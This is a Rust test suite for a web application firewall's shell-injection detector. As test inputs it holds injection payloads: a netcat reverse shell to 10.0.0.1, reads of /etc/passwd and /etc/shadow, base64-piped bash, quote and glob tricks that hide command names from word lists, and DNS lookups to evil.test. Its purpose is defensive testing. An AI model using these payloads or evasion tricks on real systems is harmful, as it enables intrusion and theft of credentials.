//! Injected commands as a shell reads them. Each attack here was run with `sh` or `bash` and did what it says;
//! the texts beside them come from forums, manuals and source code, or are built like those.

use haldir_core::{WafConfig, WafFindingKind, WafRequestView, inspect_request};

fn is_found(text: &str) -> bool {
    let cfg = WafConfig {
        enabled: true,
        inspect_post_body_bytes: 1 << 20,
        // `1";exec id"` is found as SQL first.
        syntactic_sqli: false,
        ..WafConfig::default()
    };
    let req = WafRequestView {
        method: "POST",
        path: "/search",
        query: None,
        headers: &[("Content-Type", "text/plain")],
        body: Some(text.as_bytes()),
        is_http10: false,
    };
    inspect_request(&cfg, &req).is_some_and(|f| f.kind == WafFindingKind::SyntacticShell)
}

/// Puts each command in the places where an application would run it.
fn assert_commands(commands: &[&str], places: &[&str]) {
    let missed: Vec<String> = places
        .iter()
        .flat_map(|place| commands.iter().map(|command| place.replace("{}", command)))
        .filter(|attack| !is_found(attack))
        .collect();
    assert!(missed.is_empty(), "{} not found: {missed:#?}", missed.len());
}

fn assert_texts(texts: &[&str]) {
    let wrong: Vec<&&str> = texts.iter().filter(|text| is_found(text)).collect();
    assert!(wrong.is_empty(), "taken for commands: {wrong:#?}");
}

const PLACES: &[&str] = &[
    "1;{}", "1|{}", "1||{}", "1 && {}", "1\n{}", "1\";{}\"", "1';{};'", "1;{} #", "1;{}|cat", "x$({})",
];

/// Each of these is close to a text that is left alone.
#[test]
fn commands_beside_lists_and_escapes() {
    let texts = [
        "x;\\nc 10.0.0.1 4444 -e /bin/sh", "x;\\nl /etc/hosts", "x;\\nslookup x.evil.test", "x;\\tac /proc/self/environ", "$(\\nl /etc/hosts)", "127.0.0.1;(cd /;ls)", "$(cd /;ls)",
        "foo;bar;ls", "x;eval . /etc/passwd", "1;timeout 5s cat /etc/passwd", "1;sudo -u root tac /etc/shadow",
    ];
    let missed: Vec<_> = texts.iter().filter(|text| !is_found(text)).collect();
    assert!(missed.is_empty(), "not found: {missed:#?}");
}

#[test]
fn a_name_that_is_hidden_from_a_word_list_is_still_a_command() {
    assert_commands(
        &[
            "i''d", "i\"\"d", "i\\d", "\\id", "$'id'", "$'\\x69d'", "$'\\151d'", "i$@d", "i${x}d", "w\\hoami", "who''ami", "/usr/b*/id",
            "/usr/bin/i?", "/???/c?t /???/p??s??", "c''at /etc/passwd", "ca\\t /etc/passwd", "/bin/c''at /etc/passwd", "l\\s",
        ],
        PLACES,
    );
}

#[test]
fn a_command_that_reads_the_files_of_the_system_is_found_whatever_its_name() {
    assert_commands(
        &[
            "tac /etc/passwd", "nl /etc/passwd", "less /etc/passwd", "more /etc/passwd", "sort /etc/passwd", "head -n1 /etc/shadow",
            "cut -c1-90 /etc/passwd", "dd if=/etc/passwd", "grep root /etc/passwd", "awk 1 /etc/passwd", "sed -n 1p /etc/passwd",
            "cat</etc/passwd", "cat /etc//passwd", "cat /e*/pass*", "{cat,/etc/passwd}", "{ cat /etc/passwd; }", "cp /etc/passwd /dev/stdout",
            "base64 /etc/passwd", "find /etc/passwd", "sudo tac /etc/passwd",
        ],
        PLACES,
    );
    assert_commands(
        &["tac /etc/hosts", "nl /proc/self/environ", "echo $(</etc/passwd)", "echo x>/etc/cron.d/x", "ls /etc/ssl", ". /etc/hostname 2>&1"],
        &["1;{}", "1|{}", "1 && {}", "1\n{}", "x$({})"],
    );
    assert_commands(&["tac /etc/passwd", "less /etc/shadow"], &["1`{}`", "1&{}", "a b\nc d\n{}"]);
}

#[test]
fn a_command_that_tells_about_the_machine_needs_no_argument() {
    assert_commands(
        &[
            "ls", "ls -la", "ls /", "ps", "ps aux", "ps -ef", "df", "df -h", "printenv", "ifconfig", "netstat -tln", "ip a", "ss -ltn",
            "hostname -I", "sudo -n id", "nohup id", "timeout 2 id", "env A=1 id", "exec id", "{ id; }", "id 2>&1", "id>/tmp/x",
            "ls 2>/dev/null",
        ],
        &["1;{}", "1|{}", "1||{}", "1 && {}", "1\n{}", "1\";{}\"", "x$({})"],
    );
    assert_commands(&["pwd", "(id)"], &["1;{}", "1|{}", "1 && {}", "1\n{}"]);
    assert_commands(&["ls -la", "ps aux", "sleep 5", "sudo -n id", "rm -rf /tmp/x"], &["1&{}", "1 & {}"]);
}

#[test]
fn a_command_that_answers_only_by_its_delay_or_its_effect_is_found() {
    assert_commands(&["sleep 5", "sleep 0.5", "sleep 10s", "ping -c 5 127.0.0.1", "rm -rf /tmp/x", "touch /tmp/x", "nslookup x.evil.test", "dig x.evil.test", "ping evil.test"], PLACES);
}

#[test]
fn a_command_that_is_put_together_first_is_found() {
    assert_commands(
        &["a=id;$a", "a=i;b=d;$a$b", "$(echo id)", "`echo id`", "echo id|sh", "echo aWQ=|base64 -d|bash", "`echo aWQ=|base64 -d|sh`"],
        &["1;{}", "1|{}", "1 && {}", "1\n{}"],
    );
    assert_commands(&["echo id|sh", "echo aWQ= | base64 -d | bash"], &["1$({})", "1`{}`"]);
}

#[test]
fn words_that_are_also_commands_are_text() {
    assert_texts(&[
        // Lists, tables and alternatives.
        "tshark -T json|text|ps|xml", "formats: pdf | ps | png", "first = ( ts || bs || ls || rs );", "ip;hostname;env\n10.0.0.1;web;dev",
        "event; command id", "name;\"id\";\"env\"", "less; more; head; tail", "a|sort|b", "date|host|time",
        // Sentences.
        "a; sort of", "a; more in /etc/hosts", "a; find it in /etc/hosts", "a && php module is not installed into /etc/apache2/mods-available",
        "a; echo of the past", "a; sleep 8 hours", "sleep; sleep well", "eat; sleep; repeat", "a; time id", "a; touch of class", "a; host of the show",
        "l'un; l'autre", "qu'il dorme; l'id\u{e9}e", "c'\u{e8}; d'accordo", "rock 'n' roll; r'n'b", "a; who's there", "; don't",
        "Hello,\nless is more", "Hi all,\nls does not work", "Thanks\nps: see you",
        "Mozilla/5.0 (Linux; U; Android 4.4.2; ps; SM-G7102) AppleWebKit/534.30", "a; ping me", "a; dig deeper.", "ping; dig it",
        // HTML, code and documentation.
        "when I type &quot;ls&quot; it says", "the &#39;ifconfig&#39; tool", "<b>a</b>;<i>b</i>", "<li>dev; ps</li>", "<td>name;id</td>", "$(document).ready(f);$(this).hide()",
        "docker run -v $(pwd):/app php", "DIR=\"$(cd \"$(dirname \"$0\")\" && pwd)\"", "$a=1;$b=2;$a", "var a=1;$a.b()",
        "|\\ln x|", "y \\;=\\;\\ln x", "{\"code\":\"int a;\\nc = 2;\"}", "{name}|{id}", "{user}|{pwd}", "{{service}} | {{hostname}}", "{app};{env}", "\\.(pdf|eps|ps)$", "^(ar|fa|he|ps)", "pdf|eps|ps",
        "name;email;pwd", "postgres://user:&lt;pwd&gt;@host", "run&nbsp;ls", ".map(|ls| ls.iter().cloned())", "x.search {|ls| ls.all? {|l| l } }", "|pwd |display name of current/working directory |", "$t =~ /(\\d\\d|\\d):(\\d\\d)|(\\d\\d)/",
        "matches `\\w+\\s\\w+` in", "x; /* comment */", "a; // b", "use a\\id or \\ls", "`id`s and `env`s".trim_start_matches('`'),
    ]);
}

/// Every opening starts to read a command, and none of them may read on to the end of the text.
#[test]
fn repeated_openings_take_linear_time() {
    for unit in [
        ";'", ";\"a", ";a\\", ";$'\\x", ";a''", "|{", ";(", "$(", ";a=1;$a", "&quot;ls ", ";sudo ", ";sudo", "\n/???/?", ";/*a*", ";ls<", "|echo ",
        ";$a$b", "`echo ", ";cat a", ";i$@",
    ] {
        let flood = unit.repeat((1 << 20) / unit.len());
        let started = std::time::Instant::now();
        let _ = is_found(&flood);
        assert!(started.elapsed().as_secs() < 5, "{unit:?} took {:?}", started.elapsed());
    }
}
